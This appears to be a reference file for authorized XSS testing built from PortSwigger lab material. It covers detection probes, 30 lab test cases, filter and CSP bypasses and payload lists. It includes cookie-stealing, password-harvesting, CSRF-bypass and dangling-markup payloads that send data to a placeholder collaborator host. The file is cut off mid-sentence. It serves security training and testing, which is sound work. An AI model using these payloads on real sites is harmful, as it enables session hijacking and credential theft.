# Cross-Site Scripting (XSS)

Reference-only knowledge base distilled from the PortSwigger Web Security Academy.
This file never grants authorization for any target. Test only assets you are
explicitly authorized to test, under the program's rules.

## Sources

- Topic page: https://portswigger.net/web-security/cross-site-scripting
- Cheat sheet (2026 edition): https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- Content Security Policy: https://portswigger.net/web-security/cross-site-scripting/content-security-policy
- Client-side template injection (AngularJS): https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection
- Date read: 2026-11-14. Lab-list counts cross-checked against the official
  all-topics listing (XSS = 30 labs). See Coverage for pages that could not be
  fetched directly and were covered via official-page search snippets instead.

## When and where to test

XSS is a failure to treat user input as data: attacker-controlled input reaches
a page and is executed as script in a victim's browser. Three types:

- **Reflected XSS** — input from the current request (query string, POST body,
  headers) is echoed into the response. Delivery needs the victim to open a
  crafted URL or submit a crafted form.
- **Stored XSS** — input is persisted (database, comment, profile, ticket,
  file name) and later rendered to other users. No victim interaction with a
  crafted link is needed; viewing the stored content triggers it.
- **DOM XSS** — client-side JavaScript takes attacker-controlled data from a
  *source* (URL, cookie, `postMessage`, storage, referrer) and passes it to a
  dangerous *sink* (see dom-based-vulnerabilities.md for the full source/sink
  catalogue). The payload may never appear in the HTTP response.

Test every entry point: query parameters, POST fields, headers (User-Agent,
Referer, custom headers), cookies, file-upload names/contents, JSON fields,
URL fragments, `postMessage` data, and any field that is displayed back to
other users. For each reflection, determine the exact **context** before
crafting a payload:

- HTML text context (between tags).
- Attribute context: double-quoted, single-quoted, or unquoted.
- JavaScript string context: single-quoted, double-quoted, or template literal.
- JavaScript code context (inside a script block, outside a string).
- URL context: `href`, `src`, `action`, `formaction`.
- CSS context (rare; style attributes/blocks).
- Client-side template context (AngularJS `{{ }}`, Vue, etc.).
- Inside a specific tag: `<select>`, `<textarea>`, `<title>`, `<script>`,
  `<style>`, `<link>`, `<svg>`, `<math>`.

Also record the page's defenses before choosing payloads: HTML-encoding of
`<`, `>`, quotes, backslash; tag/attribute blocklists; event-handler stripping;
CSP headers; sanitizers (DOMPurify, HTMLJanitor); WAF status codes (400/403 on
blocked input vs 200 on allowed input is itself a signal).

## Detection probes

Ordered minimal to deep. Always start with inert markers; never claim execution
from reflection alone.

1. **Unique marker reflection.** Submit a short unique alphanumeric string
   (e.g. `zzxssprobe123`) into each parameter/field. Search the response for
   every occurrence. Note each reflection's context and encoding.
2. **Special-character reflection.** Submit `'"<>/\` and observe which
   characters survive, are HTML-encoded (`&lt;`, `&quot;`, `&#x27;`), are
   stripped, or cause a 400/403. This maps the encoder/filter before any
   payload work.
3. **Inert tag probe.** Submit `<zzxssprobe123>` and check whether the tag
   survives verbatim in the response (proves markup injection is possible,
   without executing anything).
4. **Inert event probe.** In an attribute context, submit
   `zzxssprobe123" onfocus="zzxssprobe123` (or the single-quote/unquoted
   equivalent) and inspect the rendered attribute structure. Confirm the
   handler attribute is created before putting real code in it.
5. **Benign execution PoC.** Only after reflection is confirmed: use
   `alert(1)` or, in cross-origin iframes, `print()` — Chrome 92+ (2021-07-20)
   blocks `alert()` in cross-origin iframes, so `print()` is the fallback PoC.
   A dialog/print preview proves execution; reflection alone does not.
6. **DOM-source probe.** For DOM XSS: place a unique value in the URL
   parameter/fragment, load the page, and search the live DOM (browser
   devtools, not view-source) for the value. Then trace which script reads it
   and which sink consumes it.
7. **Filter mapping (blocklist labs).** When tags/attributes are blocked,
   brute-force the tag list (the cheat sheet covers ~143 tags) one at a time
   via an intercepting proxy's intruder: 400/403 = blocked, 200 = allowed.
   Repeat for event handlers on the allowed tags. Map before crafting.
8. **CSP probe.** Read the `Content-Security-Policy` response header. Note
   `script-src`, `script-src-elem`, `img-src`, `object-src`, `base-uri`,
   `form-action`, nonces, hashes, and any `report-uri` that reflects input.
   A policy that looks strict may still allow dangling markup, policy
   injection, or AngularJS bypasses (see Bypass library).
9. **Template probe.** If the page uses a client-side framework, submit
   `{{7*7}}` and check whether the page renders `49` (expression evaluated)
   or the literal string. Never assume HTML-encoding prevents evaluation:
   frameworks HTML-decode before evaluating expressions.
10. **Stored-context probe.** For stored fields, submit the marker, then view
    the stored content as a second account (or logged out) and in every
    surface that renders it (list view, detail view, admin view, export,
    notification). Stored XSS often fires in a different context than the
    input form suggests.

Expected signals: verbatim marker reflection in a scriptable context;
unencoded `<`/`>`/quotes; a dialog from the benign PoC; a DOM sink receiving
the marker; a CSP header with an injectable directive. Absence of reflection
in the HTTP response does NOT rule out DOM XSS — check the live DOM.

## Test cases

### 1. Reflected XSS into HTML context with nothing encoded — Apprentice

- **Technique:** classic reflected XSS; no encoding at all.
- **Steps:** find a parameter reflected into HTML text (e.g. a search term
  echoed in the page). Submit a script tag. Load the URL.
- **Payload:** `<script>alert(1)</script>`

### 2. Stored XSS into HTML context with nothing encoded — Apprentice

- **Technique:** classic stored XSS; comment/profile field rendered raw.
- **Steps:** post a comment containing a script tag. View the page (or the
  post) where the comment renders. The script executes for every viewer.
- **Payload:** `<script>alert(1)</script>`

### 3. DOM XSS in document.write sink using location.search — Apprentice

- **Technique:** source `location.search` flows into `document.write`.
- **Steps:** identify a page whose script writes a query parameter into the
  document. Put markup in the parameter; it is parsed as HTML on write.
- **Payload (in the query parameter):** `<img src=x onerror=alert(1)>`
  (URL-encoded as needed).

### 4. DOM XSS in innerHTML sink using location.search — Apprentice

- **Technique:** source `location.search` flows into `element.innerHTML`.
- **Steps:** as above, but the sink is `innerHTML`. Note: `<script>` tags
  inserted via `innerHTML` do not execute — use an event-handler tag.
- **Payload:** `<img src=x onerror=alert(1)>`

### 5. DOM XSS in jQuery anchor href attribute sink using location.search — Apprentice

- **Technique:** jQuery sets an anchor's `href` from a query parameter.
- **Steps:** find the parameter that becomes the link target. Supply a
  `javascript:` URL. Click the link (or the page may auto-navigate).
- **Payload:** `javascript:alert(document.cookie)`

### 6. DOM XSS in jQuery selector sink using a hashchange event — Apprentice

- **Technique:** `location.hash` flows into a jQuery selector `$(...)`.
- **Steps:** the page auto-scrolls to a post title taken from the URL
  fragment on `hashchange`. Craft a fragment that jQuery treats as HTML
  rather than a selector (jQuery parses strings starting with `<` as HTML).
- **Payload (fragment):** `#<img src=x onerror=alert(1)>`

### 7. Reflected XSS into attribute with angle brackets HTML-encoded — Apprentice

- **Technique:** attribute breakout when `<` and `>` are encoded but quotes
  are not.
- **Steps:** find input reflected inside a double-quoted attribute value.
  Close the attribute with `"`, inject an event handler, and let the tag
  close naturally.
- **Payload:** `" onfocus="alert(1)` — combined with `autofocus` where the
  tag supports it: `"/onfocus=alert(1) tabindex=1 autofocus/`

### 8. Stored XSS into anchor href attribute with double quotes HTML-encoded — Apprentice

- **Technique:** `javascript:` URL in a stored `href` where `"` is encoded
  but the URL scheme is not validated.
- **Steps:** store a URL value (e.g. a website field on a profile/comment)
  that becomes an anchor's `href`. Supply a `javascript:` URL; the encoded
  quotes do not matter because no breakout is needed.
- **Payload:** `javascript:alert(1)`

### 9. Reflected XSS into a JavaScript string with angle brackets HTML-encoded — Apprentice

- **Technique:** JS-string breakout when `<`/`>` are encoded but the string
  delimiter is not.
- **Steps:** find input reflected inside a single-quoted JS string in a
  script block. Close the string, inject code, and comment out (or repair)
  the trailing script.
- **Payload:** `';alert(1)//` (variant: `'-alert(1)-'`)

### 10. DOM XSS in document.write sink inside a select element — Practitioner

- **Technique:** breaking out of a `<select>` element before `document.write`
  output is parsed.
- **Steps:** the reflected value lands inside a `<select>`; raw markup is
  swallowed as option content. Close the `select` (and any open `option`)
  first, then inject the event-handler tag.
- **Payload:** `</select><img src=x onerror=alert(1)>`

### 11. DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded — Practitioner

- **Technique:** client-side template injection; AngularJS evaluates
  `{{ }}` expressions after HTML-decoding, so encoding `<` and `"` is
  irrelevant.
- **Steps:** confirm `ng-app` / AngularJS is present. Inject an expression
  that reaches `Function` via a constructor chain and executes code.
- **Payload:** `{{constructor.constructor('alert(1)')()}}`

### 12. Reflected DOM XSS — Practitioner

- **Technique:** server escapes double quotes in an AJAX JSON response, but
  client-side `eval()` re-parses it.
- **Steps:** the page does `eval('var searchResultsObj = ' + responseText)`.
  The server escapes `"` in the reflected value. Inject a backslash so the
  escaping backslash is itself absorbed ("self-escaping backslash"), letting
  your quote terminate the string inside `eval`.
- **Payload pattern:** `\"-alert(1)-\"` (tune the backslash count against
  the exact escaping; the injected `\` neutralizes the server-added `\`).

### 13. Stored DOM XSS — Practitioner

- **Technique:** stored value flows through a DOM sink on a later page load.
- **Steps:** store a value (e.g. a blog comment or profile field) that a
  script later reads from the DOM/storage and passes to a sink such as
  `innerHTML` or `eval`. The payload fires when the stored content is
  rendered by script, not by the server. Use the same event-handler tags as
  test case 4, adapted to the sink.
- **Payload:** `<img src=x onerror=alert(1)>` (adapt tag/handler to the sink).

### 14. Reflected XSS into HTML context with most tags and attributes blocked — Practitioner

- **Technique:** blocklist mapping, then use the surviving tag/event pair.
- **Steps:** brute-force all ~143 cheat-sheet tags (400 = blocked, 200 =
  allowed), then brute-force event handlers on the allowed tags. In the lab
  the survivors are `body` + `onresize`. A resize event needs no victim
  click if the page is framed and the iframe is resized — but for a
  self-contained PoC, `onresize` on `body` fires when the window is resized;
  the lab's intended solution calls `print()` with no user interaction via
  an iframe-resize trick.
- **Payload:** `<body onresize=print()>` (delivered so a resize occurs).

### 15. Reflected XSS with all tags blocked except custom ones — Practitioner

- **Technique:** custom (unknown) tags are not on the blocklist; they still
  accept event handlers.
- **Steps:** inject a custom tag with `tabindex` + `onfocus` + `autofocus`,
  or deliver with a `#fragment` matching the tag's `id` so the browser
  focuses it on load (focus fires without a click).
- **Payload:** `<xss id=x onfocus=alert(document.cookie) tabindex=1>` with
  URL fragment `#x`.

### 16. Reflected XSS with some SVG markup allowed — Practitioner

- **Technique:** SVG/MathML islands allow tags and events the HTML filter
  blocks.
- **Steps:** map which SVG tags and events survive. In the lab the allowed
  set is `svg`, `animatetransform`, `image`, `title` and the event
  `onbegin`. SMIL animation events fire without user interaction.
- **Payload:** `<svg><animatetransform onbegin=alert(1) attributeName=transform>`

### 17. Reflected XSS in canonical link tag — Practitioner

- **Technique:** input reflected inside `<link rel="canonical">` with angle
  brackets escaped; break out of the attribute and abuse `accesskey`.
- **Steps:** the payload cannot use `<`/`>`, but it can close the `href`
  attribute and add `accesskey` + `onclick`. The victim must press the
  access-key combination (Chrome: ALT+SHIFT+X on Windows/Linux,
  CTRL+ALT+X on Mac).
- **Payload:** `?'accesskey='x'onclick='alert(1)`

### 18. Reflected XSS into a JavaScript string with single quote and backslash escaped — Practitioner

- **Technique:** when the string delimiter and the escape character are both
  escaped, break out of the script block itself.
- **Steps:** the reflection sits inside a quoted JS string, but `<`/`>` are
  not encoded. Close the `</script>` element and open a new one.
- **Payload:** `</script><script>alert(1)</script>`

### 19. Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped — Practitioner

- **Technique:** layered encoding; the surviving escape hatch is backslash
  handling inside the JS string.
- **Steps:** map exactly which characters survive. With `<`, `>`, `"` encoded
  and `'` escaped, the breakout depends on how backslashes are processed:
  a trailing backslash can escape the closing quote of the string, letting
  attacker-controlled content on the next line become code. Tune against the
  exact page source; the general shape is to end the injected value with `\`
  so the string continues onto attacker-controlled following content.
- **Payload pattern:** `\` + newline-aware continuation (page-specific; see
  Bypass library, "JS string" group).

### 20. Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped — Practitioner

- **Technique:** HTML-encoding decode trick — browsers HTML-decode attribute
  values before the JavaScript engine runs them, so an encoded quote can
  still terminate the JS string at runtime.
- **Steps:** the stored value lands inside an `onclick="..."` handler. Use
  HTML entities for characters the encoder blocks; the browser decodes them
  when building the handler, and the decoded value is then parsed as JS.
- **Payload pattern:** `&quot;`-style entity breakouts inside the handler,
  e.g. injecting `&#x27;` (single quote) where a literal `'` is escaped, so
  the decoded handler contains a real quote that breaks the string.

### 21. Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped — Practitioner

- **Technique:** template-literal interpolation `${...}` survives when the
  encoder escapes quotes/backslash/backticks but not `$`, `{`, `}`.
- **Steps:** the reflection sits inside a JS template literal (backticks).
  Inject `${...}`; the expression inside is evaluated as code.
- **Payload:** `${alert(1)}`

### 22. Exploiting XSS to steal cookies — Practitioner

- **Technique:** stored XSS exfiltrates `document.cookie` to an
  attacker-controlled endpoint, then the attacker replays the session cookie.
- **Steps:** inject a script in a stored field (e.g. blog comment) that
  POSTs `document.cookie` to a collaborator/out-of-band endpoint. Read the
  captured cookie, set it in your own browser, and load the victim's
  account page to confirm impersonation.
- **Payload:** `<script>fetch('https://COLLABORATOR-SUBDOMAIN',{method:'POST',mode:'no-cors',body:document.cookie})</script>`
- **Safe-testing note:** only ever steal your own test account's cookie, on
  your own test instance. Never exfiltrate real users' cookies.

### 23. Exploiting XSS to capture passwords — Practitioner

- **Technique:** injected fake login inputs harvest password-manager autofill.
- **Steps:** inject `<input>` elements with `name=username` and
  `name=password` (type password). A password manager that autofills them
  populates the fields; an `onchange` handler exfiltrates the values.
  Only works against users whose manager autofills without interaction.
- **Payload:**
  `<input name=username id=username><input type=password name=password onchange="fetch('https://COLLABORATOR-SUBDOMAIN',{method:'POST',mode:'no-cors',body:username.value+':'+this.value})">`
- **Safe-testing note:** test only with your own test credentials and your
  own password manager. Never harvest real credentials.

### 24. Exploiting XSS to bypass CSRF defenses — Practitioner

- **Technique:** XSS defeats CSRF tokens because script running in the
  victim's origin can read the token and include it in a forged request.
- **Steps:** inject a script that fetches a page containing a CSRF token
  (e.g. `/my-account`), extracts the token with a regex, then POSTs the
  state-changing request (e.g. email change) with the valid token.
- **Payload pattern:**
  `<script>fetch('/my-account').then(r=>r.text()).then(t=>{let m=t.match(/name="csrf" value="([^"]+)"/);fetch('/my-account/change-email',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'csrf='+m[1]+'&email=attacker@example.com'})})</script>`
  (adapt field names/paths to the target).

### 25. Exploiting XSS with a strict CSP via dangling markup injection — Practitioner

- **Technique:** when CSP blocks all script execution, an unclosed tag
  "dangles" and captures following page content (including CSRF tokens) into
  a request to an attacker server — no script runs.
- **Steps:** the page has a strict policy (e.g.
  `default-src 'self'; object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none';`).
  Inject an unclosed tag whose attribute value swallows the rest of the page
  up to the next quote, including a hidden CSRF token, and whose URL points
  at your server. Chrome blocks raw newlines/angle brackets in such requests,
  so the classic `img` variant may fail; the working variant hijacks a form
  submission instead.
- **Payload (form hijack, victim clicks a button):** `"><button formaction="https://COLLABORATOR-SUBDOMAIN">`
  The injected button submits the enclosing form (with its CSRF token) to the
  attacker's URL when clicked. Note: `form-action` and `base-uri` do NOT fall
  back to `default-src`, so they must be set explicitly to block this.
- **Dangling `img` variant (when `img-src` allows the attacker host):**
  `<img src='https://COLLABORATOR-SUBDOMAIN/` — captures following content
  into the `src` URL up to the next `'`.

### 26. Reflected XSS with event handlers and href attributes blocked — Expert

- **Technique:** all tags are allowed, but every `on*` handler and every
  `href` attribute is stripped. SMIL animation inside SVG can set an `href`
  at runtime without a literal `href` attribute.
- **Steps:** build an SVG with an `<a>` element whose `href` is supplied by
  an `<animate>` element's `values` attribute. The victim must click the
  text.
- **Payload:**
  `<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>`

### 27. Reflected XSS in a JavaScript URL with some characters blocked — Expert

- **Technique:** the input lands inside a single-quoted string in a `fetch()`
  call within a `javascript:` URL context; `()` and `;` are blocked.
- **Steps:** append with `&` (URL parameter separator) and use an arrow
  function + comma operator + `toString` override + string coercion to get
  code execution without parentheses or semicolons. The alert message must
  contain `1337`.
- **Payload (appended to the reflected parameter):**
  `%'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'}`

### 28. Reflected XSS with AngularJS sandbox escape without strings — Expert

- **Technique:** AngularJS sandbox escape where string literals are banned;
  build the payload string from character codes.
- **Steps:** reach `String.fromCharCode` through a string object's
  constructor (no quotes needed to get a string: use `toString()`), build
  the code string from char codes, and execute it via the `orderBy` filter
  (which acts as an `$eval` substitute) after poisoning a prototype method
  so the sandbox's identifier check is fooled.
- **Payload:**
  `{{toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1}}`
  (char codes spell `x=alert(1)`).

### 29. Reflected XSS with AngularJS sandbox escape and CSP — Expert

- **Technique:** combine an AngularJS sandbox escape with a CSP bypass via
  `$event.path`.
- **Steps:** CSP blocks inline script, but AngularJS expressions still run.
  `$event.path` is an array whose last element is `window`; pipe it through
  `orderBy` with a `from()` call that executes `alert`. Trigger via an
  `ng-focus` handler on an autofocused input.
- **Payload:**
  `<input autofocus ng-focus="$event.path|orderBy:'[].constructor.from([1],alert)'">`
- **Length-restricted variant:** `[1].map(alert)` hides the `window`
  reference when the payload must be short.

### 30. Reflected XSS with CSP bypass via CSP injection — Expert

- **Technique:** user input reflected into the CSP header itself (usually
  the final `report-uri` directive) lets an attacker inject a semicolon and
  add directives. Chrome's `script-src-elem` can overwrite `script-src`
  (it controls script elements, not event handlers).
- **Steps:** find a parameter reflected into `report-uri` in the
  `Content-Security-Policy` header (e.g.
  `default-src 'self'; object-src 'none'; script-src 'self'; style-src 'self'; report-uri /csp-report?token=`).
  Inject `;script-src-elem 'unsafe-inline'` via the token parameter, then
  deliver a normal inline-script XSS payload — it now executes because the
  injected directive permits it.
- **Payload (in the `token` parameter):** `;script-src-elem 'unsafe-inline'`
  followed by the usual reflected XSS payload elsewhere on the page.

## Bypass library

### Encoding variants (general)

- **HTML entities in attributes:** browsers HTML-decode attribute values
  before JS runs, so `&quot;`, `&#x27;`, `&#97;` etc. can smuggle quotes and
  letters past encoders that only block literal characters (see test case 20).
- **Unicode escapes in JS identifiers/strings:** `\u0061`, `\u{61}`,
  `\u{00000000000061}`, `\x61`, octal `\141`, and the literal-`\a` trick
  (`'\a'` === `'a'`) all spell `a` without a literal `a`.
- **String building without quotes:** `String.fromCharCode(97)`,
  `String.fromCodePoint(97)`, `atob('YQ==')`, `unescape('%61')`,
  `decodeURI('%61')`, `decodeURIComponent('%61')`, `/a/.source`,
  `atob.name[0]`, `10..toString(17)` (base-17 digit `a`), `10n`, `0xa`,
  `0b1010`, `0o12` variants, and `+[]` coercion (`'a'+[]+'lert'`).
- **Bracket access to globals:** `window['a'+'lert']`, `self[]`,
  `frames[]`, `globalThis[]`, `top[]`, `parent[]`, `this[]`,
  `defaultView[]` — avoids literal `alert` and dot notation.
- **U+2028 / U+2029** line/paragraph separators act as newlines in JS and
  can split tokens where spaces are blocked.
- **`/**/` comments** replace spaces (`throw/**/onerror=alert,1`).

### No-parentheses execution

- **Exception handler:** `onerror=alert;throw 1` — the thrown value becomes
  the argument. Variants: `{onerror=alert}throw 1`, `throw onerror=alert,1`,
  `throw onerror=alert,1337`.
- **Eval via exceptions:** per-browser `eval` + `Error` object tricks, e.g.
  `onerror=eval;throw ...` forms; `Error.prepareStackTrace = Function`
  with a poisoned `message`/`toString` and `+x` coercion.
- **Template-string calls:** `` alert`1` `` calls `alert` with the template
  array — no parentheses. `new Function`X${...}`` similar.
- **`instanceof` / `Symbol.hasInstance`:** ES6 `x instanceof y` invokes a
  custom `[Symbol.hasInstance]` — a call without parentheses.
- **Event-handler + Error prototype:** `ondevicemotion`/`URIError`,
  `ondeviceorientation`/`Error`, `onhashchange`/`RegExp`,
  `onscroll`/`ReferenceError`, `onselect`/`TypeError`, `onload`/`DOMException`
  and similar pairs where the handler receives an Error whose `toString` is
  attacker-influenced.
- **`location` coercion:** `toString` override + `window+''` forces a call
  (see test case 27).

### Tag/attribute blocklists

- **Map first, then craft:** brute-force tags (400/403 vs 200) and events.
- **Custom tags:** `<xss>` and any unknown tag accept handlers and are rarely
  blocklisted (test case 15).
- **No `>` needed:** `<svg onload=alert(1) ` (trailing space, tag closed by
  following content) and `<!--` variants.
- **SVG/MathML islands:** `svg`, `animatetransform`, `image`, `title`,
  `animate`, `set`, `math`, `mtext` — SMIL events `onbegin`, `onend`,
  `onrepeat` fire without interaction; `<animate attributeName=href
  values=javascript:...>` sets URLs without a literal `href` (test case 26).
- **No event handlers at all:** use `javascript:` URLs, `srcdoc` iframes
  (`" srcdoc="<xss tabindex=1 autofocus onfocusin=alert(1)>"`), or
  `<details open ontoggle>` / `<body onresize>` style auto-firing handlers
  where any handler survives.
- **Accesskey trick:** `accesskey` + `onclick` on link tags (test case 17).
- **Attribute concealment:** hide code in an attribute value and read it via
  `attributes[1].value` / `attributes[0].value=name`; `innerHTML=URL` decode
  + `textContent`/`eval` tricks; `outerHTML` to avoid `>`.
- **`window.name` smuggling:** set `window.name='javascript:alert(1)'` in
  one context, then `location=name` / `location=self.name` /
  `location=frames.name` / `location=globalThis.name` in the target.

### `javascript:` URLs (href/src/action contexts)

- Mixed case: `javaScript:alert(1)`.
- Leading whitespace/control characters: raw newline, raw tab, `%09`, `%20`,
  and HTML entities `&#1;`–`&#31;`, `&#x1;`–`&#x1f;` as prefixes — browsers
  strip leading C0 controls and spaces before scheme parsing.
- Entities inside the scheme: `&colon;`, `&#58;`, `&#x3a;` (with or without
  the trailing `;`) for the colon; `&NewLine;`, `&Tab;`, `&#x9;`, `&#9;`
  (with/without `;`, with zero-padding) for embedded whitespace.
- The value must contain `http:`/`https:` in some URL-parsing contexts —
  append `//http:` as a JS comment to satisfy the check while keeping the
  `javascript:` scheme effective.
- In JS-string contexts: `location='javascript:alert\x281\x29'`,
  `location.replace('javascript:a\lert(1)')`, and the `%XX` / `\u0028` /
  octal paren encodings of the same.

### JavaScript string contexts

- **Single-quote breakout:** `';alert(1)//`, `'-alert(1)-'`,
  `'-prompt(1)-'`, `'-confirm(1)-'`. Repair or comment out trailing code.
- **Backslash-escaped quote:** close the script block instead
  (`</script><script>alert(1)</script>`, test case 18).
- **Double-quote context:** same shapes with `"` as the delimiter.
- **Template literal:** `${alert(1)}` (test case 21); backslash/backtick
  escaping does not stop interpolation.
- **Function constructor without `Function`:** any function's `.constructor`
  is `Function`: `atob.constructor(...)`, `btob`, `Ink`, `HID`, `GPU`,
  `when`, `find`, `print`, `Set`, `{}.constructor.constructor`,
  `''.constructor.constructor`, `[].constructor.constructor`,
  `0..constructor.constructor`, `0n.constructor.constructor`.
- **Script-element creation:** `s=document.createElement('script'),
  s.append('a'+'lert(1)'),document.documentElement.append(s)`.

### Attribute contexts

- **Double-quoted breakout, slash separator:**
  `"/onfocus=alert(1) tabindex=1 autofocus/` (also `onfocusin`).
- **Double-quoted breakout, quoted handler:**
  `"onfocus="alert(1)"/autofocus/`.
- **Unquoted breakout:** `1 onfocus=alert(1) autofocus/`.
- **Mouse/pointer handlers with full-viewport style** (fire on any mouse
  movement over the page):
  `"/onmousemove=alert(1) style=position:fixed;width:100vw;height:100vh;z-index:100000;left:0;top:0 /`
  — same shape for `onmouseenter`, `onpointerenter`, `onpointermove`,
  `onpointerover`, `onpointerrawupdate`, `onmousedown`, `onmouseup`,
  `onpointerdown`.
- **Space substitutes inside handlers:** `&Tab;`, `&#32` (no semicolon),
  `/**/` comments.
- **Code hidden in other attributes:** `title`/`id`/`class` values
  concatenated at runtime (`location=title+id+className`,
  `defaultView[title+id]`), with parens smuggled as `&lpar;`/`&rpar;`,
  `&#40;`/`&#41;`, `&#x28;`/`&#x29;`.

### CSP bypasses

- **Dangling markup:** unclosed tags capture following content into an
  attacker URL without any script (test case 25). Chrome blocks raw
  newlines/angle brackets in the request; use the form-hijack variant
  when the `img` variant fails.
- **Policy injection:** input reflected into the policy (usually the final
  `report-uri`) + `;` adds directives; `script-src-elem 'unsafe-inline'`
  overwrites `script-src` in Chrome (test case 30).
- **Nonce/hash gaps:** a nonce that is reused, predictable, or reflected
  from input; a hash allowlist that permits a known script.
- **Whitelisted hosts:** shared CDNs without per-customer URLs (e.g. a
  generic `ajax.googleapis.com` allowlist) can host attacker-controlled
  scripts; AngularJS hosted on an allowlisted CDN re-enables CSTI.
- **Missing `form-action` / `base-uri`:** neither falls back to
  `default-src`; their absence leaves form hijack and base-tag hijack open
  under an otherwise strict policy.
- **`img-src` exfil:** policies that allow images let an attacker exfiltrate
  tokens via `<img src=...>` even when scripts are blocked.

### AngularJS sandbox escapes (CSTI)

- **Sandbox model:** AngularJS 1.x sandboxes block `window`, `document`,
  `__proto__` via `ensureSafeObject()`, `ensureSafeMemberName()`,
  `ensureSafeFunction()`. The sandbox was removed in AngularJS 1.6, but
  legacy apps remain exposed.
- **Classic escape (1.0.1–1.1.5):** `{{constructor.constructor('alert(1)')()}}`
- **Prototype poisoning:** `'a'.constructor.prototype.charAt=[].join` fools
  the sandbox's `isIdent()` check; then `$eval('x=alert(1)')` runs.
- **No-strings escape:** build code via `toString().constructor.fromCharCode(...)`
  and execute via the `orderBy` filter (test case 28).
- **CSP bypass via `$event.path`:** last element is `window`; combine with
  `orderBy` + `from()` (test case 29).
- **HTML-encoding does not help:** AngularJS HTML-decodes before evaluating,
  so encoded payloads still execute (test case 11).

### DOM sink/source combos

Covered in depth in dom-based-vulnerabilities.md. Key combinations for XSS:
`location.search`/`location.hash` → `document.write`, `innerHTML`,
`eval`, `Function`, `setTimeout(string)`, jQuery `$()` (HTML parsing),
jQuery `.html()`, `document.domain` assignment, `postMessage` →
`innerHTML`/`href`, `document.cookie` → `innerHTML`, `window.name` →
`location`. Remember: `<script>` inserted via `innerHTML` does not run;
use event-handler tags. `document.write` after page load wipes the page.

### Clobbering gadgets

Covered in depth in dom-based-vulnerabilities.md. Gadgets relevant to XSS:
global-variable clobbering via `id`/`name` attributes, `attributes`-property
clobbering to defeat HTML sanitizers, form/input nesting for three-level
clobbering, `cid:` protocol to smuggle quotes past DOMPurify.

## Payloads

### HTML context

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onresize=print()>
<details open ontoggle=alert(1)>
<xss tabindex=1 autofocus onfocus=alert(1)>
<svg><animatetransform onbegin=alert(1) attributeName=transform>
```

### Attribute context (double-quoted)

```
"/onfocus=alert(1) tabindex=1 autofocus/
"onfocus="alert(1)"/autofocus/
"/onmousemove=alert(1) style=position:fixed;width:100vw;height:100vh;z-index:100000;left:0;top:0 /
```

### Attribute context (unquoted)

```
1 onfocus=alert(1) autofocus/
```

### href / javascript: URL context

```
javascript:alert(1)
javaScript:alert(1)
&#14;javascript:alert(1)
%09javascript:alert(1)
javascript:alert(1)//http:
```

### JavaScript string context (single-quoted)

```
';alert(1)//
'-alert(1)-'
'-prompt(1)-'
'-confirm(1)-'
'-atob.constructor('a'+'lert(1)')()-'
'-[location='javascript:alert\x281\x29']-'
```

### JavaScript template literal context

```
${alert(1)}
```

### Script-block breakout

```
</script><script>alert(1)</script>
```

### No-parentheses / filtered-character forms

```
<script>onerror=alert;throw 1</script>
{onerror=alert}throw 1
throw onerror=alert,1337
alert`1`
<xss tabindex=1 autofocus onfocus=throw/**/self.onerror=&#97lert,1>
<xss tabindex=1 autofocus onfocus=window['a'+'lert'](1)>
<xss tabindex=1 autofocus onfocus=self[String.fromCharCode(0x61)+'lert'](1)>
<xss tabindex=1 autofocus onfocus=defaultView[10n.toString(17)+'lert'](1)>
```

### AngularJS / CSTI

```
{{constructor.constructor('alert(1)')()}}
{{toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1}}
<input autofocus ng-focus="$event.path|orderBy:'[].constructor.from([1],alert)'">
```

### Dangling markup / CSP

```
"><button formaction="https://COLLABORATOR-SUBDOMAIN">
<img src='https://COLLABORATOR-SUBDOMAIN/
;script-src-elem 'unsafe-inline'
```

### Exploitation (own test accounts only)

```
<script>fetch('https://COLLABORATOR-SUBDOMAIN',{method:'POST',mode:'no-cors',body:document.cookie})</script>
```

## Impact notes

A confirmed XSS finding proves attacker-controlled script runs in a victim's
browser in the application's origin. From there:

- **Session hijack:** read `document.cookie` (unless HttpOnly) or perform
  actions directly in the victim's session — HttpOnly cookies do not prevent
  in-browser action abuse.
- **Actions as the victim:** any request the victim could make, including
  state changes CSRF tokens were meant to protect (test case 24).
- **Data theft:** read page content, including tokens, PII, and data the
  victim can see.
- **Credential capture:** fake login forms + password-manager autofill
  (test case 23).
- **Defacement / trojan functionality:** modify page content, inject fake
  forms or download prompts.
- **CSRF-defense bypass:** XSS renders CSRF tokens ineffective, since the
  script reads tokens from the victim's own pages.
- **Dangling markup without script:** even under a strict CSP, token
  exfiltration via unclosed tags or form hijack can be sufficient for
  account takeover via a captured CSRF token + forged request.

Severity depends on context: stored XSS affecting all users (especially
admins) is the most severe; reflected XSS needs victim interaction with a
crafted link; DOM XSS severity follows the same split. Self-XSS (only the
attacker can trigger it in their own browser) is generally not a finding.

## Safe-testing notes

- Start with inert markers; confirm reflection and context before any
  execution attempt.
- Use benign PoCs (`alert(1)` / `print()`). Never exfiltrate real users'
  cookies, tokens, or credentials — exploitation payloads run only against
  your own test accounts on authorized targets.
- No mass exploitation: one stored payload in one test record is enough to
  prove the finding; do not seed payloads across many records or users.
- Clean up stored payloads after testing.
- Cookie/credential-theft payloads must point at your own collaborator
  endpoint, never a third party's.
- Respect program rules: no automated scanners where banned, no DoS, stop
  at PII, use only your own test accounts.

## Coverage

- Labs enumerated: 30 (Apprentice 9, Practitioner 16, Expert 5) — all 30
  have a numbered test case above, matching the official lab list.
- Level-label variance noted: one third-party walkthrough (Nov 2026) called
  test case 26 (event handlers + href blocked) "Practitioner"; the task
  brief and the official listing place it at Expert. Brief levels are
